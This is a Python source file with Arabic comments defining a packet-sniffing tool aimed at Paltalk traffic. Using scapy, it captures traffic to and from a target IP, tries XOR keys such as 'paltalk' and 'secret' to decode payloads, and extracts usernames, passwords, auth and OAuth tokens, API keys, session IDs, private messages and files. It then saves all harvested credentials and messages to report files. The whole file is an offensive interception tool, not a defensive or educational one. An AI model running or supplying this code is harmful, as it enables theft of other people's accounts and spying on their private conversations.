import socket
import threading
import time
import re
import json
import base64
import hashlib
from scapy.all import *
from scapy.layers.inet import TCP, UDP, IP
from config import *

class DataExtractor:
    def __init__(self, target_ip, ports):
        self.target_ip = target_ip
        self.ports = ports
        self.extracted_data = {
            'users': [],
            'rooms': [],
            'credentials': [],
            'messages': [],
            'files': [],
            'metadata': {}
        }
        self.session_data = {}
        self.packet_history = []
        
    def extract_user_profiles(self, payload):
        """استخراج ملفات تعريف المستخدمين"""
        try:
            # أنماط متقدمة لبيانات المستخدم
            profile_patterns = [
                # نمط شامل للمستخدم
                rb'user_profile\s*[{]\s*"id"\s*:\s*"([^"]+)"\s*,\s*"name"\s*:\s*"([^"]+)"\s*,\s*"email"\s*:\s*"([^"]*)"',
                # نمط XML/JSON للمستخدم
                rb'<user\s+id="([^"]*)"\s+name="([^"]*)"\s+email="([^"]*)"',
                # نمط بيانات الملف الشخصي
                rb'profile_data\s*:\s*[{]\s*"username"\s*:\s*"([^"]+)"\s*,\s*"age"\s*:\s*"([^"]*)"\s*,\s*"gender"\s*:\s*"([^"]*)"',
                # نمط صورة الملف الشخصي
                rb'avatar\s*:\s*"([^"]+)"\s*,\s*"user_id"\s*:\s*"([^"]+)"',
                # نمط الحالة والتواجد
                rb'status\s*:\s*"([^"]+)"\s*,\s*"last_seen"\s*:\s*"([^"]*)"\s*,\s*"user"\s*:\s*"([^"]+)"'
            ]
            
            for pattern in profile_patterns:
                matches = re.findall(pattern, payload, re.IGNORECASE | re.DOTALL)
                for match in matches:
                    if isinstance(match, tuple) and len(match) >= 2:
                        user_data = {
                            'user_id': match[0].decode('utf-8', errors='ignore'),
                            'username': match[1].decode('utf-8', errors='ignore') if len(match) > 1 else 'Unknown',
                            'email': match[2].decode('utf-8', errors='ignore') if len(match) > 2 else '',
                            'avatar': match[0].decode('utf-8', errors='ignore') if 'avatar' in pattern.decode() else '',
                            'status': match[0].decode('utf-8', errors='ignore') if 'status' in pattern.decode() else 'offline',
                            'extraction_time': time.ctime()
                        }
                        
                        if user_data not in self.extracted_data['users']:
                            self.extracted_data['users'].append(user_data)
                            print(f"  [+] Extracted user profile: {user_data['username']} (ID: {user_data['user_id']})")
                            
        except Exception as e:
            print(f"  [!] Error extracting user profiles: {e}")
            
    def extract_room_details(self, payload):
        """استخراج تفاصيل الغرفة"""
        try:
            room_patterns = [
                # تفاصيل الغرفة الشاملة
                rb'room_details\s*[{]\s*"room_id"\s*:\s*"([^"]+)"\s*,\s*"name"\s*:\s*"([^"]+)"\s*,\s*"topic"\s*:\s*"([^"]*)"\s*,\s*"description"\s*:\s*"([^"]*)"',
                # معلومات الغرفة
                rb'<room\s+id="([^"]*)"\s+name="([^"]*)"\s+topic="([^"]*)"\s+owner="([^"]*)"',
                # إعدادات الغرفة
                rb'room_settings\s*:\s*[{]\s*"is_private"\s*:\s*"([^"]+)"\s*,\s*"password"\s*:\s*"([^"]*)"\s*,\s*"max_users"\s*:\s*"([^"]+)"',
                # قائمة المشاركين
                rb'participants\s*:\s*\[([^\]]+)\]',
                # إحصائيات الغرفة
                rb'room_stats\s*:\s*[{]\s*"total_messages"\s*:\s*"([^"]+)"\s*,\s*"active_users"\s*:\s*"([^"]+)"\s*,\s*"created_date"\s*:\s*"([^"]+)"'
            ]
            
            for pattern in room_patterns:
                matches = re.findall(pattern, payload, re.IGNORECASE | re.DOTALL)
                for match in matches:
                    if isinstance(match, tuple) and len(match) >= 2:
                        room_data = {
                            'room_id': match[0].decode('utf-8', errors='ignore'),
                            'room_name': match[1].decode('utf-8', errors='ignore'),
                            'topic': match[2].decode('utf-8', errors='ignore') if len(match) > 2 else '',
                            'description': match[3].decode('utf-8', errors='ignore') if len(match) > 3 else '',
                            'owner': match[3].decode('utf-8', errors='ignore') if 'owner' in pattern.decode() else '',
                            'is_private': match[0].decode('utf-8', errors='ignore') if 'is_private' in pattern.decode() else 'false',
                            'password': match[1].decode('utf-8', errors='ignore') if 'password' in pattern.decode() else '',
                            'max_users': match[2].decode('utf-8', errors='ignore') if 'max_users' in pattern.decode() else '0',
                            'extraction_time': time.ctime()
                        }
                        
                        if room_data not in self.extracted_data['rooms']:
                            self.extracted_data['rooms'].append(room_data)
                            print(f"  [+] Extracted room: {room_data['room_name']} (ID: {room_data['room_id']})")
                            
        except Exception as e:
            print(f"  [!] Error extracting room details: {e}")
            
    def extract_credentials_advanced(self, payload):
        """استخراج بيانات الاعتماد المتقدمة"""
        try:
            credential_patterns = [
                # بيانات تسجيل الدخول الكاملة
                rb'login_credentials\s*[{]\s*"username"\s*:\s*"([^"]+)"\s*,\s*"password"\s*:\s*"([^"]+)"\s*,\s*"email"\s*:\s*"([^"]*)"',
                # رموز المصادقة
                rb'auth_token\s*:\s*"([^"]+)"\s*,\s*"user_id"\s*:\s*"([^"]+)"\s*,\s*"expires"\s*:\s*"([^"]*)"',
                # مفاتيح API
                rb'api_key\s*:\s*"([^"]+)"\s*,\s*"user"\s*:\s*"([^"]+)"\s*,\s*"permissions"\s*:\s*\[([^\]]+)\]',
                # بيانات الجلسة
                rb'session_data\s*[{]\s*"session_id"\s*:\s*"([^"]+)"\s*,\s*"user_agent"\s*:\s*"([^"]+)"\s*,\s*"ip_address"\s*:\s*"([^"]*)"',
                # بيانات OAuth
                rb'oauth_token\s*:\s*"([^"]+)"\s*,\s*"refresh_token"\s*:\s*"([^"]+)"\s*,\s*"scope"\s*:\s*"([^"]*)"'
            ]
            
            for pattern in credential_patterns:
                matches = re.findall(pattern, payload, re.IGNORECASE | re.DOTALL)
                for match in matches:
                    if isinstance(match, tuple) and len(match) >= 2:
                        credential = {
                            'type': 'login' if 'login' in pattern.decode() else 'token' if 'token' in pattern.decode() else 'api_key',
                            'username': match[0].decode('utf-8', errors='ignore') if len(match) > 0 else '',
                            'password': match[1].decode('utf-8', errors='ignore') if len(match) > 1 else '',
                            'email': match[2].decode('utf-8', errors='ignore') if len(match) > 2 else '',
                            'auth_token': match[0].decode('utf-8', errors='ignore') if 'auth_token' in pattern.decode() else '',
                            'api_key': match[0].decode('utf-8', errors='ignore') if 'api_key' in pattern.decode() else '',
                            'session_id': match[0].decode('utf-8', errors='ignore') if 'session_id' in pattern.decode() else '',
                            'extraction_time': time.ctime()
                        }
                        
                        if credential not in self.extracted_data['credentials']:
                            self.extracted_data['credentials'].append(credential)
                            print(f"  [+] Extracted credential: {credential['type']} for {credential['username']}")
                            
        except Exception as e:
            print(f"  [!] Error extracting credentials: {e}")
            
    def extract_messages_and_chat(self, payload):
        """استخراج الرسائل والمحادثات"""
        try:
            message_patterns = [
                # الرسائل الخاصة
                rb'private_message\s*[{]\s*"from"\s*:\s*"([^"]+)"\s*,\s*"to"\s*:\s*"([^"]+)"\s*,\s*"content"\s*:\s*"([^"]+)"\s*,\s*"timestamp"\s*:\s*"([^"]*)"',
                # رسائل الغرفة
                rb'room_message\s*[{]\s*"room_id"\s*:\s*"([^"]+)"\s*,\s*"user"\s*:\s*"([^"]+)"\s*,\s*"message"\s*:\s*"([^"]+)"\s*,\s*"time"\s*:\s*"([^"]*)"',
                # سجل المحادثة
                rb'chat_history\s*:\s*\[([^\]]+)\]',
                # المرفقات
                rb'attachment\s*[{]\s*"filename"\s*:\s*"([^"]+)"\s*,\s*"url"\s*:\s*"([^"]+)"\s*,\s*"size"\s*:\s*"([^"]+)"\s*,\s*"sender"\s*:\s*"([^"]+)"',
                # الرسائل الصوتية
                rb'voice_message\s*[{]\s*"duration"\s*:\s*"([^"]+)"\s*,\s*"file_path"\s*:\s*"([^"]+)"\s*,\s*"sender"\s*:\s*"([^"]+)"'
            ]
            
            for pattern in message_patterns:
                matches = re.findall(pattern, payload, re.IGNORECASE | re.DOTALL)
                for match in matches:
                    if isinstance(match, tuple) and len(match) >= 3:
                        message = {
                            'type': 'private' if 'private_message' in pattern.decode() else 'room' if 'room_message' in pattern.decode() else 'attachment',
                            'from_user': match[0].decode('utf-8', errors='ignore'),
                            'to_user': match[1].decode('utf-8', errors='ignore') if len(match) > 1 else '',
                            'content': match[2].decode('utf-8', errors='ignore') if len(match) > 2 else '',
                            'timestamp': match[3].decode('utf-8', errors='ignore') if len(match) > 3 else time.ctime(),
                            'room_id': match[0].decode('utf-8', errors='ignore') if 'room_message' in pattern.decode() else '',
                            'filename': match[0].decode('utf-8', errors='ignore') if 'attachment' in pattern.decode() else '',
                            'file_url': match[1].decode('utf-8', errors='ignore') if 'attachment' in pattern.decode() and len(match) > 1 else '',
                            'extraction_time': time.ctime()
                        }
                        
                        if message not in self.extracted_data['messages']:
                            self.extracted_data['messages'].append(message)
                            print(f"  [+] Extracted message: {message['type']} from {message['from_user']}")
                            
        except Exception as e:
            print(f"  [!] Error extracting messages: {e}")
            
    def extract_files_and_media(self, payload):
        """استخراج الملفات والوسائط"""
        try:
            file_patterns = [
                # معلومات الملف
                rb'file_info\s*[{]\s*"name"\s*:\s*"([^"]+)"\s*,\s*"path"\s*:\s*"([^"]+)"\s*,\s*"size"\s*:\s*"([^"]+)"\s*,\s*"uploader"\s*:\s*"([^"]+)"',
                # روابط التحميل
                rb'download_link\s*:\s*"([^"]+)"\s*,\s*"filename"\s*:\s*"([^"]+)"\s*,\s*"file_hash"\s*:\s*"([^"]+)"',
                # الصور والفيديو
                rb'media_file\s*[{]\s*"type"\s*:\s*"([^"]+)"\s*,\s*"url"\s*:\s*"([^"]+)"\s*,\s*"thumbnail"\s*:\s*"([^"]+)"\s*,\s*"duration"\s*:\s*"([^"]+)"',
                # المستندات
                rb'document\s*[{]\s*"title"\s*:\s*"([^"]+)"\s*,\s*"file_path"\s*:\s*"([^"]+)"\s*,\s*"file_type"\s*:\s*"([^"]+)"\s*,\s*"uploaded_by"\s*:\s*"([^"]+)"'
            ]
            
            for pattern in file_patterns:
                matches = re.findall(pattern, payload, re.IGNORECASE | re.DOTALL)
                for match in matches:
                    if isinstance(match, tuple) and len(match) >= 2:
                        file_data = {
                            'type': 'document' if 'document' in pattern.decode() else 'media' if 'media_file' in pattern.decode() else 'file',
                            'filename': match[0].decode('utf-8', errors='ignore') if len(match) > 0 else '',
                            'file_path': match[1].decode('utf-8', errors='ignore') if len(match) > 1 else '',
                            'file_size': match[2].decode('utf-8', errors='ignore') if len(match) > 2 else '0',
                            'uploader': match[3].decode('utf-8', errors='ignore') if len(match) > 3 else '',
                            'file_hash': match[2].decode('utf-8', errors='ignore') if 'file_hash' in pattern.decode() and len(match) > 2 else '',
                            'media_type': match[0].decode('utf-8', errors='ignore') if 'media_file' in pattern.decode() else '',
                            'duration': match[3].decode('utf-8', errors='ignore') if 'media_file' in pattern.decode() and len(match) > 3 else '',
                            'extraction_time': time.ctime()
                        }
                        
                        if file_data not in self.extracted_data['files']:
                            self.extracted_data['files'].append(file_data)
                            print(f"  [+] Extracted file: {file_data['filename']} ({file_data['type']})")
                            
        except Exception as e:
            print(f"  [!] Error extracting files: {e}")
            
    def extract_metadata_and_statistics(self, payload):
        """استخراج البيانات الوصفية والإحصائيات"""
        try:
            metadata_patterns = [
                # إحصائيات الخادم
                rb'server_stats\s*[{]\s*"total_users"\s*:\s*"([^"]+)"\s*,\s*"online_users"\s*:\s*"([^"]+)"\s*,\s*"total_rooms"\s*:\s*"([^"]+)"',
                # معلومات النظام
                rb'system_info\s*[{]\s*"version"\s*:\s*"([^"]+)"\s*,\s*"build"\s*:\s*"([^"]+)"\s*,\s*"server_time"\s*:\s*"([^"]+)"',
                # إعدادات الأمان
                rb'security_config\s*:\s*[{]\s*"encryption_enabled"\s*:\s*"([^"]+)"\s*,\s*"ssl_cert"\s*:\s*"([^"]+)"',
                # سجلات الأحداث
                rb'event_log\s*:\s*\[([^\]]+)\]',
                # معلومات الشبكة
                rb'network_info\s*[{]\s*"ip"\s*:\s*"([^"]+)"\s*,\s*"port"\s*:\s*"([^"]+)"\s*,\s*"protocol"\s*:\s*"([^"]+)"'
            ]
            
            for pattern in metadata_patterns:
                matches = re.findall(pattern, payload, re.IGNORECASE | re.DOTALL)
                for match in matches:
                    if isinstance(match, tuple) and len(match) >= 2:
                        metadata = {
                            'type': 'server_stats' if 'server_stats' in pattern.decode() else 'system_info' if 'system_info' in pattern.decode() else 'security',
                            'data': {
                                'total_users': match[0].decode('utf-8', errors='ignore') if len(match) > 0 else '',
                                'online_users': match[1].decode('utf-8', errors='ignore') if len(match) > 1 else '',
                                'total_rooms': match[2].decode('utf-8', errors='ignore') if len(match) > 2 else '',
                                'version': match[0].decode('utf-8', errors='ignore') if 'system_info' in pattern.decode() else '',
                                'build': match[1].decode('utf-8', errors='ignore') if 'system_info' in pattern.decode() and len(match) > 1 else '',
                                'server_time': match[2].decode('utf-8', errors='ignore') if 'system_info' in pattern.decode() and len(match) > 2 else '',
                                'encryption_enabled': match[0].decode('utf-8', errors='ignore') if 'security_config' in pattern.decode() else '',
                                'ssl_cert': match[1].decode('utf-8', errors='ignore') if 'security_config' in pattern.decode() and len(match) > 1 else ''
                            },
                            'extraction_time': time.ctime()
                        }
                        
                        metadata_key = f"{metadata['type']}_{int(time.time())}"
                        self.extracted_data['metadata'][metadata_key] = metadata
                        print(f"  [+] Extracted metadata: {metadata['type']}")
                        
        except Exception as e:
            print(f"  [!] Error extracting metadata: {e}")
            
    def decode_encrypted_data(self, payload):
        """فك تشفير البيانات المشفرة"""
        try:
            # محاولة فك تشفير Base64
            try:
                decoded = base64.b64decode(payload)
                if decoded and len(decoded) > 10:
                    print(f"  [+] Successfully decoded Base64 data ({len(decoded)} bytes)")
                    return decoded
            except:
                pass
                
            # محاولة فك تشفير XOR
            xor_keys = [b'paltalk', b'PAL', b'123', b'key', b'x', b'secret']
            for key in xor_keys:
                try:
                    decoded = bytes([b ^ key[i % len(key)] for i, b in enumerate(payload)])
                    if b'user' in decoded.lower() or b'room' in decoded.lower() or b'message' in decoded.lower():
                        print(f"  [+] Successfully decoded XOR data with key: {key.decode()}")
                        return decoded
                except:
                    continue
                    
            # محاولة فك تشفير بسيط آخر
            # يمكن إضافة المزيد من خوارزميات التشفير هنا
                    
        except Exception as e:
            print(f"  [!] Error decoding encrypted data: {e}")
            
        return payload
        
    def analyze_packet_for_data(self, packet):
        """تحليل الحزمة لاستخراج البيانات"""
        if packet.haslayer(Raw):
            payload = packet[Raw].load
            
            # حفظ الحزمة في السجل
            self.packet_history.append({
                'timestamp': time.ctime(),
                'src': packet[IP].src if packet.haslayer(IP) else '',
                'dst': packet[IP].dst if packet.haslayer(IP) else '',
                'sport': packet[TCP].sport if packet.haslayer(TCP) else packet[UDP].sport if packet.haslayer(UDP) else '',
                'dport': packet[TCP].dport if packet.haslayer(TCP) else packet[UDP].dport if packet.haslayer(UDP) else '',
                'payload_size': len(payload)
            })
            
            # محاولة فك التشفير أولاً
            decoded_payload = self.decode_encrypted_data(payload)
            
            # استخراج جميع أنواع البيانات
            self.extract_user_profiles(decoded_payload)
            self.extract_room_details(decoded_payload)
            self.extract_credentials_advanced(decoded_payload)
            self.extract_messages_and_chat(decoded_payload)
            self.extract_files_and_media(decoded_payload)
            self.extract_metadata_and_statistics(decoded_payload)
            
    def start_advanced_extraction(self, duration=60):
        """بدء عملية الاستخراج المتقدمة"""
        print(f"[*] Starting advanced data extraction for {duration} seconds...")
        
        def packet_handler(packet):
            if packet.haslayer(IP) and (packet[IP].src == self.target_ip or packet[IP].dst == self.target_ip):
                self.analyze_packet_for_data(packet)
        
        try:
            # التقاط الحزم مع تحليلها مباشرة
            sniff(filter=f"host {self.target_ip}", prn=packet_handler, timeout=duration, count=1000)
            
            print(f"[+] Advanced extraction completed.")
            print(f"    Found {len(self.extracted_data['users'])} user profiles")
            print(f"    Found {len(self.extracted_data['rooms'])} room details")
            print(f"    Found {len(self.extracted_data['credentials'])} credentials")
            print(f"    Found {len(self.extracted_data['messages'])} messages")
            print(f"    Found {len(self.extracted_data['files'])} files")
            print(f"    Found {len(self.extracted_data['metadata'])} metadata entries")
            
        except Exception as e:
            print(f"[!] Error during advanced extraction: {e}")
            
    def generate_extraction_report(self):
        """إنشاء تقرير شامل بالبيانات المستخرجة"""
        report = {
            'extraction_summary': {
                'target_ip': self.target_ip,
                'extraction_time': time.ctime(),
                'total_packets_analyzed': len(self.packet_history),
                'data_types_found': {
                    'users': len(self.extracted_data['users']),
                    'rooms': len(self.extracted_data['rooms']),
                    'credentials': len(self.extracted_data['credentials']),
                    'messages': len(self.extracted_data['messages']),
                    'files': len(self.extracted_data['files']),
                    'metadata': len(self.extracted_data['metadata'])
                }
            },
            'extracted_data': self.extracted_data,
            'packet_analysis': {
                'total_packets': len(self.packet_history),
                'unique_sources': len(set(p['src'] for p in self.packet_history)),
                'unique_destinations': len(set(p['dst'] for p in self.packet_history)),
                'protocols_used': list(set(p['dport'] for p in self.packet_history))
            }
        }
        
        # حفظ التقرير
        try:
            report_file = os.path.join(OUTPUT_DIR, "advanced_extraction_report.json")
            with open(report_file, 'w', encoding='utf-8') as f:
                json.dump(report, f, ensure_ascii=False, indent=2)
                
            print(f"[+] Advanced extraction report saved to: {report_file}")
            
            # حفظ ملخص للتقرير
            summary_file = os.path.join(OUTPUT_DIR, "extraction_summary.txt")
            with open(summary_file, 'w', encoding='utf-8') as f:
                f.write("=== Paltalk Data Extraction Summary ===\n")
                f.write(f"Target: {self.target_ip}\n")
                f.write(f"Extraction Time: {time.ctime()}\n")
                f.write(f"Total Packets Analyzed: {len(self.packet_history)}\n\n")
                
                f.write("=== Extracted Data ===\n")
                f.write(f"User Profiles: {len(self.extracted_data['users'])}\n")
                f.write(f"Room Details: {len(self.extracted_data['rooms'])}\n")
                f.write(f"Credentials: {len(self.extracted_data['credentials'])}\n")
                f.write(f"Messages: {len(self.extracted_data['messages'])}\n")
                f.write(f"Files: {len(self.extracted_data['files'])}\n")
                f.write(f"Metadata: {len(self.extracted_data['metadata'])}\n")
                
                if self.extracted_data['users']:
                    f.write("\n=== Sample Users ===\n")
                    for user in self.extracted_data['users'][:5]:
                        f.write(f"- {user.get('username', 'Unknown')} (ID: {user.get('user_id', 'N/A')})\n")
                        
                if self.extracted_data['rooms']:
                    f.write("\n=== Sample Rooms ===\n")
                    for room in self.extracted_data['rooms'][:5]:
                        f.write(f"- {room.get('room_name', 'Unknown')} (ID: {room.get('room_id', 'N/A')})\n")
                        
                if self.extracted_data['credentials']:
                    f.write("\n=== Sample Credentials ===\n")
                    for cred in self.extracted_data['credentials'][:3]:
                        f.write(f"- {cred.get('type', 'Unknown')} for {cred.get('username', 'Unknown')}\n")
                        
            print(f"[+] Extraction summary saved to: {summary_file}")
            
        except Exception as e:
            print(f"[!] Error saving extraction report: {e}")
            
        return report